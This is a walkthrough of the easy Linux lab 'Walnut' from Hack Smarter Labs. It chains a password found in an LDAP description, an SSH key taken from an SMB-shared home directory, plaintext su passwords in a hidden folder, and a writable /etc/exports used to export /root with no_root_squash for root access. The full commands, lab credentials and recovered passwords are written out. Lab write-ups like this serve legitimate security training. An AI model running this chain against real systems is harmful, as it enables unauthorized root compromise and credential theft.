---
title: "Walnut 🐿️"
date: 2026-12-02
summary: "An easy-difficulty Linux lab chaining a password left in an LDAP description, an SSH key in a home directory shared over SMB, plaintext passwords stored for a su wrapper script, and an ACL-writable /etc/exports behind a sudo-permitted NFS restart to export root's home directory with no_root_squash."
platforms: ["Hack Smarter Labs"]
tags: ["Linux"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Walnut machine card"
  hidden: true
---

In this walkthrough, we will be compromising Walnut, an easy-difficulty Linux machine from Hack Smarter Labs. It is an assumed-breach lab, and the credentials we start with fail over SSH and map to Guest over SMB, but they bind to the host's OpenLDAP directory. The entry for an account named `automation` carries a password in its description, and that password opens an SMB share that turns out to be the account's home directory, private SSH key included. A shell as `automation` turns up a wrapper script that feeds other users' passwords into `su` from a hidden folder, and the password for `localjob3` survives only in a `.bak` file. `localjob3` can restart the NFS server through sudo, and an ACL lets it write `/etc/exports`. We export `/root` with `no_root_squash`, restart the service, and read root's home directory over NFS as root.

![Walnut machine card](images/machine-card.png)

Created by: [TheKeen](https://www.hacksmarter.org/courses/966a53e1-2045-42c5-9724-0efbe438172e)

Let's get started.

## Objective

You have been assigned a penetration test on a critical Linux server in the client's environment. The primary objective is to gain root-level access to this system to demonstrate maximum impact from the engagement.

Initial Access:

The client has provided you with credentials for an "Assumed Breach" scenario.

**Starting Credentials**

```
username: larryburns
password: IloveMontgommery!
Host: walnut.local
```

## Scope

**Target:** `10.1.152.83`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.1.152.83 -- -sC -sV
```

```
PORT      STATE SERVICE     REASON         VERSION
22/tcp    open  ssh         syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a1:50:1d:04:de:66:51:74:29:2d:8e:87:af:5d:7d:17 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDAe2OGwLE70VoJDOkmnOr88x5SbEbR7mN7xhBqklK0Eyhcd9Edl4BwWaZmZ04fp2XG5bcRYfVYvD6LCxNDXSQk=
|   256 4a:db:47:8c:fa:61:66:2e:22:e5:df:da:bb:b3:ce:c5 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIrrcUB1RZkqREz6oXnJ6JoTHvvkQfCehxAricf5Lelq
111/tcp   open  rpcbind     syn-ack ttl 62 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      38911/tcp   mountd
|   100005  1,2,3      45622/udp   mountd
|   100005  1,2,3      53185/tcp6  mountd
|   100005  1,2,3      54681/udp6  mountd
|   100021  1,3,4      37623/tcp6  nlockmgr
|   100021  1,3,4      38662/udp   nlockmgr
|   100021  1,3,4      40731/tcp   nlockmgr
|   100021  1,3,4      43208/udp6  nlockmgr
|   100024  1          35345/udp6  status
|   100024  1          37302/udp   status
|   100024  1          37941/tcp   status
|   100024  1          44267/tcp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
139/tcp   open  netbios-ssn syn-ack ttl 62 Samba smbd 4
389/tcp   open  ldap        syn-ack ttl 62 OpenLDAP 2.2.X - 2.3.X
445/tcp   open  netbios-ssn syn-ack ttl 62 Samba smbd 4
2049/tcp  open  nfs_acl     syn-ack ttl 62 3 (RPC #100227)
37941/tcp open  status      syn-ack ttl 62 1 (RPC #100024)
38911/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
40731/tcp open  nlockmgr    syn-ack ttl 62 1-4 (RPC #100021)
48747/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
55735/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH is on 22, Samba on 139 and 445, OpenLDAP on 389, and NFS on 2049, with rpcbind on 111 and the NFS helper services, `mountd`, `nlockmgr`, and `status`, on high ports. The Objective names the host as `walnut.local`, so we add it to `/etc/hosts` before continuing.

We try the provided credentials over SSH first.

```
ssh larryburns@10.1.152.83
```

```
The authenticity of host '10.1.152.83 (10.1.152.83)' can't be established.
ED25519 key fingerprint is: SHA256:9TOwy8Eh/hVF5PEdV/z7to2IyeMked+UZMJXlA4HGcY
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:13: [hashed name]
    ~/.ssh/known_hosts:18: [hashed name]
    ~/.ssh/known_hosts:19: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.1.152.83' (ED25519) to the list of known hosts.
larryburns@10.1.152.83's password: 
Permission denied, please try again.
larryburns@10.1.152.83's password: 
```

![SSH denied for larryburns](images/ssh-larryburns-denied.png)

*SSH refusing the provided larryburns password with Permission denied*

SSH rejects them.

## SMB Enumeration

We enumerate shares as `larryburns` with NetExec.

```
nxc smb 10.1.152.83 -u 'larryburns' -p 'IloveMontgommery!' --shares
```

```
SMB         10.1.152.83     445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.152.83     445    WALNUT           [+] local\larryburns:IloveMontgommery! (Guest)
SMB         10.1.152.83     445    WALNUT           [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

![Guest SMB session as larryburns](images/smb-larryburns-guest.png)

*NetExec marking the larryburns session (Guest), with share enumeration denied*

NetExec returns `[+]` but marks the session `(Guest)`, which means Samba treats it as the guest account rather than as `larryburns`. Listing shares is denied.

## Access as automation

OpenLDAP on 389 is next. ldapsearch queries an LDAP directory, and an OpenLDAP directory typically names a POSIX account by `uid` under `ou=People` rather than by `cn` as Active Directory does, so we bind as `larryburns` with a `uid` DN and search from `dc=walnut,dc=local`.

```
ldapsearch -x -H ldap://walnut.local -D "uid=larryburns,ou=people,dc=walnut,dc=local" -w 'IloveMontgommery!' -b "dc=walnut,dc=local"
```

```
# automation, People, walnut.local
dn: uid=automation,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: automation
sn: automation
givenName: automation
cn: automation
displayName: automation
uidNumber: 7789
gidNumber: 7789
gecos: automation
loginShell: /bin/bash
homeDirectory: /home/automation
description: old pw asdh023incasdahff9 please change pw on all servers
```

![LDAP entry for automation](images/ldap-automation-description.png)

*ldapsearch returning the automation entry with an old password left in its description*

The bind works, and the output is trimmed here to the one entry that stands out. The description on `automation` holds what it calls an old password, `asdh023incasdahff9`, with a reminder to change it on all servers. We try it over SMB.

```
nxc smb 10.1.152.83 -u 'automation' -p 'asdh023incasdahff9' --shares
```

```
SMB         10.1.152.83     445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.152.83     445    WALNUT           [+] local\automation:asdh023incasdahff9 
SMB         10.1.152.83     445    WALNUT           [*] Enumerated shares
SMB         10.1.152.83     445    WALNUT           Share           Permissions     Remark
SMB         10.1.152.83     445    WALNUT           -----           -----------     ------
SMB         10.1.152.83     445    WALNUT           print$          READ            Printer Drivers
SMB         10.1.152.83     445    WALNUT           automation      READ,WRITE      automation share
SMB         10.1.152.83     445    WALNUT           IPC$                            IPC Service (walnut server (Samba, Ubuntu))
```

![Validating automation](images/smb-automation-shares.png)

*Validating automation credentials with NetExec*

The password still works. With no `(Guest)` marker this time, the session is `automation`'s own, with READ and WRITE on a share named `automation`.

## Shell as automation (user.txt)

We connect to the share with smbclient.

```
smbclient //10.1.152.83/'automation' -U 'walnut.local/automation%asdh023incasdahff9'
```

```
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Wed Dec  2 17:34:43 2026
  ..                                  D        0  Wed Dec  2 17:34:43 2026
  .bash_history                       H       10  Sun Aug 30 09:04:58 2026
  scripts                             D        0  Thu Sep 18 16:28:59 2025
  .ssh                               DH        0  Fri Sep 19 09:39:26 2025
  .hidden                            DH        0  Thu Sep 18 15:22:44 2025
  .cache                             DH        0  Thu Sep 18 09:38:52 2025
  .lesshst                            H       20  Thu Sep 18 15:24:25 2025
  user.txt                            N       33  Sun Aug 30 08:53:47 2026
  .viminfo                            H    11817  Thu Sep 18 16:28:59 2025

                8408452 blocks of size 1024. 2712788 blocks available
```

![User flag in the automation share](images/smb-user-flag.png)

*smbclient listing the automation share with user.txt listed in its root*

The share holds `user.txt` and a `.ssh` folder. We download the flag first.

```
smb: \> get user.txt
getting file \user.txt of size 33 as user.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
```

Then we look inside `.ssh`.

```
smb: \> cd .ssh
smb: \.ssh\> dir
  .                                   D        0  Fri Sep 19 09:39:26 2025
  ..                                  D        0  Wed Dec  2 17:34:43 2026
  id_rsa.pub                          N      576  Thu Sep 18 09:12:15 2025
  id_rsa                              N     2610  Thu Sep 18 09:12:15 2025
  authorized_keys                     N      576  Fri Sep 19 09:39:26 2025

                8408452 blocks of size 1024. 2712788 blocks available
smb: \.ssh\> get id_rsa
getting file \.ssh\id_rsa of size 2610 as id_rsa (7.9 KiloBytes/sec) (average 7.9 KiloBytes/sec)
```

![Private key in the share](images/smb-ssh-key.png)

*The .ssh folder in the automation share holding id_rsa, downloaded over smbclient*

The `.ssh` folder holds a private key, `id_rsa`, which we download as well. SSH refuses to use a private key that other users can read, so we restrict it to our own account with `chmod 600`.

```
chmod 600 id_rsa
```

We log in with the key.

```
ssh -i id_rsa automation@walnut.local
```

```
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-138-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Last login: Sun Aug 30 12:58:35 2026 from 10.0.0.247
automation@walnut:~$
```

![SSH as automation](images/ssh-automation.png)

*SSH key login landing a shell as automation on Walnut*

The key logs us in as `automation`.

## Shell as localjob3

In the `automation` shell, the home directory has a `scripts` folder.

```
cd scripts

ls
```

```
logs  runScript.sh
```

`runScript.sh` is the one to read.

```
cat runScript.sh
```

```
#!/bin/bash

PARM1="$1"
PARM2=`echo -n "$1" | md5sum | cut -d' ' -f 1`
PARM3="$2"
DATE=`date +%d.%m.%Y-%Hh%m.%S`

su - "$PARM1" -c "$PARM3" < /home/automation/.hidden/"$PARM2" > /home/automation/scripts/logs/"$1"-"$DATE".log
```

![runScript.sh contents](images/runscript.png)

*runScript.sh piping a file from .hidden, named for the MD5 of the username, into su*

The script runs a command (`$2`) as another user (`$1`) through `su`, with the output going to a timestamped log in `scripts/logs`. `su` would normally wait for that user's password at the keyboard, but the `<` hands it a file instead: one in `/home/automation/.hidden` named after the MD5 hash of the username, so each file should hold that user's password.

We step back to the home directory and list it.

```
cd ..
```

```
ls -la
```

```
total 48
drwxr-x--- 6 automation automation  4096 Dec  2 22:34 .
drwxr-xr-x 7 root       root        4096 Sep 18  2025 ..
-rw------- 1 automation automation    10 Aug 30 13:04 .bash_history
drwx------ 2 automation automation  4096 Sep 18  2025 .cache
drwx------ 2 automation automation  4096 Sep 18  2025 .hidden
-rw------- 1 automation automation    20 Sep 18  2025 .lesshst
drwx------ 2 automation automation  4096 Sep 19  2025 .ssh
-rw------- 1 automation automation 11817 Sep 18  2025 .viminfo
drwxrwxr-x 3 automation automation  4096 Sep 18  2025 scripts
-rw------- 1 automation automation    33 Aug 30 12:53 user.txt
```

The listing matches the share file for file, so the `automation` share is this home directory. We look inside `.hidden`.

```
cd .hidden

ls -la
```

```
total 24
drwx------ 2 automation automation 4096 Sep 18  2025 .
drwxr-x--- 6 automation automation 4096 Dec  2 22:34 ..
-rw------- 1 automation automation   21 Sep 18  2025 4f378611beed879f4f62a43ac18452a9
-rw------- 1 automation automation   21 Sep 18  2025 af5f60ab1fe78c4a34e37c9cb4cc58b8
-rw------- 1 automation automation   21 Sep 18  2025 b410af005ed0c033fd5e89720fdf2d57
-rw------- 1 automation automation    0 Sep 18  2025 b4d2ab0ea77f3306355ac7b2bcfcd614
-rw------- 1 automation automation   21 Sep 18  2025 b4d2ab0ea77f3306355ac7b2bcfcd614.bak
```

![Password files in .hidden](images/hidden-files.png)

*Four files in .hidden named by MD5 hash, one of them empty with a .bak copy beside it*

Four files are named by hash, and one of them has a `.bak` copy beside it. We read the first.

```
cat 4f378611beed879f4f62a43ac18452a9
```

```
brYfZknjTirtrPgM8V65
```

We read `/etc/passwd` for the local accounts.

```
cat /etc/passwd
```

```
localjob1:x:5000:5000:,,,:/home/localjob1:/bin/bash
localjob2:x:5001:5001:,,,:/home/localjob2:/bin/bash
localjob3:x:5002:5002:,,,:/home/localjob3:/bin/bash
localjob4:x:5003:5003:,,,:/home/localjob4:/bin/bash
```

The output is trimmed to the four `localjob` accounts. We hash each username with the same command the script uses.

```
echo -n "localjob1" | md5sum | cut -d' ' -f 1
echo -n "localjob2" | md5sum | cut -d' ' -f 1
echo -n "localjob3" | md5sum | cut -d' ' -f 1
echo -n "localjob4" | md5sum | cut -d' ' -f 1
```

![MD5 of each localjob username](images/md5-usernames.png)

*MD5 hashes of the four localjob usernames, each matching a file name in .hidden*

Each hash matches a file name. The first file is `localjob1`'s, and its password works with `su`, but nothing on that account moves us forward.

`localjob3`'s file is the empty one, so the script would hand `su` nothing for it. The `.bak` beside it is 21 bytes like the others, so back in the `automation` shell we read that instead.

```
cat b4d2ab0ea77f3306355ac7b2bcfcd614.bak
```

```
vyZzRcreRGDjbq9t19Tb
```

We switch to `localjob3` with it.

```
su localjob3
```

```
Password: 
localjob3@walnut:/home/automation/.hidden$
```

![su to localjob3](images/su-localjob3.png)

*su switching from the automation shell to localjob3*

The `.bak` holds `localjob3`'s password.

## NFS Root Access

As `localjob3`, we check what sudo allows.

```
sudo -l
```

```
Matching Defaults entries for localjob3 on walnut:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User localjob3 may run the following commands on walnut:
    (ALL) NOPASSWD: /usr/bin/systemctl restart nfs-kernel-server.service
```

![sudo privileges for localjob3](images/sudo-privileges.png)

*sudo -l showing localjob3 can restart nfs-kernel-server as root without a password*

`localjob3` can restart the NFS server as root with no password. A restart reloads `/etc/exports`, the file that defines what NFS shares and to whom, so the rule is worth something only if we can also write that file.

```
ls -lah /etc/exports 
```

```
-rw-rw-r--+ 1 root root 390 Sep 19  2025 /etc/exports
```

The trailing `+` means the file carries an extended ACL on top of the owner, group, and other bits. `ls` does not print it, so we read it with getfacl.

```
getfacl /etc/exports
```

```
getfacl: Removing leading '/' from absolute path names
# file: etc/exports
# owner: root
# group: root
user::rw-
user:localjob3:rw-
group::r--
mask::rw-
other::r--
```

![ACL on /etc/exports](images/exports-acl.png)

*/etc/exports carrying an extended ACL, with getfacl showing a rw- entry for localjob3*

`localjob3` has its own entry, `user:localjob3:rw-`, so it can write the file. The `rw-` in the group position of the `ls` mode is the ACL mask, not the root group's permission, which getfacl lists as `r--`.

By default NFS squashes root: a request from UID 0 on a client is mapped to the unprivileged `nobody` account rather than treated as root. The `no_root_squash` option turns that off for an export, so an export of `/root` with it hands root's home directory to anyone who connects as UID 0. We open the file in vim and add that export for any host.

```
vim /etc/exports
```

The line we add:

```
/root *(rw,sync,no_root_squash)
```

Still as `localjob3`, we restart the service to load it.

```
sudo /usr/bin/systemctl restart nfs-kernel-server.service
```

From Kali, NetExec enumerates the exports.

```
nxc nfs 10.1.152.83 --enum-shares
```

```
NFS         10.1.152.83     50709  10.1.152.83      [*] Supported NFS versions: (3, 4) (root escape:True)
NFS         10.1.152.83     50709  10.1.152.83      [*] Enumerating NFS Shares Directories
NFS         10.1.152.83     50709  10.1.152.83      [+] /root
NFS         10.1.152.83     50709  10.1.152.83      UID        Perms    File Size      File Path                                     Access List    
NFS         10.1.152.83     50709  10.1.152.83      ---        -----    ---------      ---------                                     -----------    
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      33.0B          /root/root.txt                                *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      130.0B         /root/.bash_history                           *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      161.0B         /root/.profile                                *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      0B             /root/.ssh/authorized_keys                    *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      6.2KB          /root/.cache/update-manager-core/meta-release-lts *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      0B             /root/.cache/motd.legal-displayed             *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      20.0B          /root/.lesshst                                *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      3.0KB          /root/.bashrc                                 *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      10.7KB         /root/.viminfo                                *              
NFS         10.1.152.83     50709  10.1.152.83      0          rw-      -              /root/.local/share/nano/                      *  
```

![The /root export over NFS](images/nfs-root-export.png)

*NetExec listing the new /root export with root.txt listed among the files it reads as UID 0*

NetExec's NFS client sends the UID that owns whatever it is reading, 0 for root's files, and `no_root_squash` has the server treat that as root. Every entry under `/root` comes back with read and write, `root.txt` included. The export is live, so the edit to `/etc/exports` took effect.

We download the flag.

```
nxc nfs 10.1.152.83 --get-file '/root/root.txt' root.txt
```

```
NFS         10.1.152.83     50709  10.1.152.83      [*] Supported NFS versions: (3, 4) (root escape:True)
NFS         10.1.152.83     50709  10.1.152.83      [*] Downloading /root/root.txt to root.txt
NFS         10.1.152.83     50709  10.1.152.83      File successfully downloaded from /root/root.txt to root.txt
```

![root.txt downloaded over NFS](images/nfs-get-root-flag.png)

*NetExec downloading root.txt from the /root export over NFS, with root.txt listed afterward*

## Final Thoughts

I started with the first password file and got `localjob1`, which went nowhere, so the `.bak` was my second pick. At first glance I read `/etc/exports` as read-only to `localjob3`, until I noticed the `+` at the end of its mode string.

Credentials belong in a password manager, not a directory description, and a password marked old needs rotating. A home directory has no place on an SMB share, and this one handed over a private key that logs in as its owner. A script that runs commands as other users belongs in a scoped sudo rule, not a folder of their passwords piped into `su`. A sudo rule to restart NFS is root for anyone who can write `/etc/exports`, so that file should be writable by root alone, ACLs included.

— 0xB1rd
